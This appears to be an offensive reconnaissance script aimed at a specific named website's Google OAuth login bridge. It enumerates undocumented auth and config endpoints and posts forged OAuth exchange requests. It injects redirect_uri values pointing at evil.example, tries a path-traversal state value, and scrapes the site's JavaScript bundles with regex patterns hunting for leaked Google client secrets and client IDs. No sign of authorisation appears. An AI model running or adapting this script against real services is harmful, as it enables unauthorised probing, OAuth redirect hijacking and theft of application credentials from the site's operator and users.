#!/usr/bin/env python3
# g.hotkey.top Google OAuth bridge probe (intent 245540)
import json, time, urllib.request, urllib.error, re, sys

BASE = 'https://g.hotkey.top'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
DELAY = 1.3
LOG = []

def log(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True)
    LOG.append(s)

def call(path, data=None, method=None, extra=None, timeout=40):
    h = {'User-Agent': UA, 'Accept': 'application/json, text/plain, */*', 'Origin': BASE, 'Referer': BASE + '/'}
    if extra: h.update(extra)
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h['Content-Type'] = 'application/json'
    req = urllib.request.Request(BASE + path, data=body, headers=h, method=method or ('POST' if data is not None else 'GET'))
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read().decode('utf-8', 'replace')
            return r.status, dict(r.headers), b, time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read().decode('utf-8', 'replace')
        except Exception: b = ''
        return e.code, dict(e.headers), b, time.time() - t0
    except Exception as ex:
        return -1, {}, 'ERR ' + repr(ex), time.time() - t0

def show(tag, method, path, st, hd, b, dt):
    loc = hd.get('Location') or hd.get('location') or ''
    sc = hd.get('Set-Cookie') or ''
    log(f"[{tag}] {method} {path} -> {st} ({dt:.1f}s) len={len(b)} loc={loc[:200]} sc={sc[:160]}")
    log("    BODY: " + b[:800].replace("\n", " ")[:800])

def main():
    log("G540 START", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime())); sys.stdout.flush()

    # A. public baselines
    for p in ["/api/health", "/api/turnstile-config", "/api/me"]:
        st, hd, b, dt = call(p); show("A", "GET", p, st, hd, b, dt); time.sleep(DELAY)

    # B. Google OAuth endpoints (GET)
    gpaths = ["/api/auth/google/url",
              "/api/auth/google/url?account_id=1",
              "/api/auth/google/url?owner_id=1",
              "/api/auth/google/url?account_id=1&owner_id=1",
              "/api/auth/google/config",
              "/api/auth/google/callback",
              "/api/auth/google/callback?code=testcode&state=teststate",
              "/api/auth/google/callback?error=access_denied&state=teststate",
              "/api/auth/google/accounts",
              "/api/auth/google",
              "/api/auth/google/status",
              "/api/auth/google/authorize",
              "/api/auth/google/start",
              "/api/auth/google/client",
              "/api/auth/google/client-id",
              "/api/oauth/google/url",
              "/api/oauth/google/exchange",
              "/api/auth/google/redirect"]
    for p in gpaths:
        st, hd, b, dt = call(p); show("B", "GET", p, st, hd, b, dt); time.sleep(DELAY)

    # C. exchange POST probes
    ex = [(None, {"state": "x", "code": "y"}),
          (None, {}),
          (None, {"code": "y"}),
          (None, {"state": "x", "code": "4/0AaaaTestCodeNotReal"}),
          (None, {"state": "x", "code": "y", "redirect_uri": "https://evil.example/cb"}),
          (None, {"state": "x", "code": "y", "redirect_uri": "https://g.hotkey.top/api/auth/google/callback"}),
          (None, {"state": "../../x", "code": "y"})]
    for _, bodyobj in ex:
        st, hd, b, dt = call("/api/auth/google/exchange", data=bodyobj)
        show("C", "POST", "/api/auth/google/exchange " + json.dumps(bodyobj), st, hd, b, dt); time.sleep(DELAY)

    # C2. GET on exchange
    st, hd, b, dt = call("/api/auth/google/exchange"); show("C2", "GET", "/api/auth/google/exchange", st, hd, b, dt); time.sleep(DELAY)

    # D. redirect_uri / state / scope tampering on url endpoint (param fuzz)
    tp = ["/api/auth/google/url?redirect_uri=https://evil.example/cb",
          "/api/auth/google/url?redirect_uri=//evil.example/cb",
          "/api/auth/google/url?state=test123",
          "/api/auth/google/url?scope=openid+email",
          "/api/auth/google/url?account_id=99999",
          "/api/auth/google/url?owner_id=99999",
          "/api/auth/google/url?mode=login",
          "/api/auth/google/url?mode=manual"]
    for p in tp:
        st, hd, b, dt = call(p); show("D", "GET", p, st, hd, b, dt); time.sleep(DELAY)

    # E. candidate public config endpoints
    for p in ["/api/config", "/api/public/config", "/api/public-config", "/api/settings/public",
              "/api/auth/config", "/api/env", "/api/version", "/api/info", "/api/auth/me",
              "/api/session", "/api/auth/session"]:
        st, hd, b, dt = call(p); show("E", "GET", p, st, hd, b, dt); time.sleep(DELAY)

    # F. homepage + JS bundles -> hunt client_secret / GOCSPX / client_id / redirect_uri
    st, hd, b, dt = call("/", extra={"Accept": "text/html"})
    log(f"[F] GET / -> {st} len={len(b)}")
    open('/tmp/g540_index.html', 'w').write(b)
    srcs = re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', b)
    hrefs = re.findall(r'href=["\']([^"\']+\.(?:js|css)[^"\']*)["\']', b)
    log("[F] script srcs:", srcs[:20], "hrefs:", hrefs[:20])
    jsblobs = []
    for s in sorted(set(srcs + [h for h in hrefs if h.endswith('.js')])):
        u = s if s.startswith('http') else (BASE + (s if s.startswith('/') else '/' + s))
        try:
            req = urllib.request.Request(u, headers={'User-Agent': UA, 'Accept': '*/*'})
            with urllib.request.urlopen(req, timeout=40) as r:
                t = r.read().decode('utf-8', 'replace')
            log(f"[F] JS {u} -> {len(t)} bytes")
            jsblobs.append((u, t))
        except Exception as e:
            log(f"[F] JS {u} ERR {e!r}")
        time.sleep(DELAY)
    pats = [r'GOCSPX-[A-Za-z0-9_-]{5,}', r'[0-9]{6,}-[a-z0-9]{8,}\.apps\.googleusercontent\.com',
            r'client_secret["\':\s=]{1,6}[A-Za-z0-9_-]{8,}', r'client_id["\':\s=]{1,6}[A-Za-z0-9_.-]{8,}',
            r'redirect_uri["\':\s=]{1,6}[^"\',\s]{5,}', r'accounts\.google\.com[^\s"\']{0,120}',
            r'googleusercontent\.com[^\s"\']{0,120}', r'oauth2[^\s"\']{0,120}']
    for u, t in jsblobs:
        for pat in pats:
            for m in re.finditer(pat, t):
                s = max(0, m.start() - 120); e = min(len(t), m.end() + 120)
                log(f"[F-MATCH] {u} pat={pat} :: ...{t[s:e]}...".replace("\n", " ")[:600])
    log("G540 DONE", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
    open('g540_out.txt', 'w').write("\n".join(LOG) + "\n")

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        import traceback; traceback.print_exc()
        open('g540_out.txt', 'w').write("\n".join(LOG) + "\nFATAL " + repr(e) + "\n")
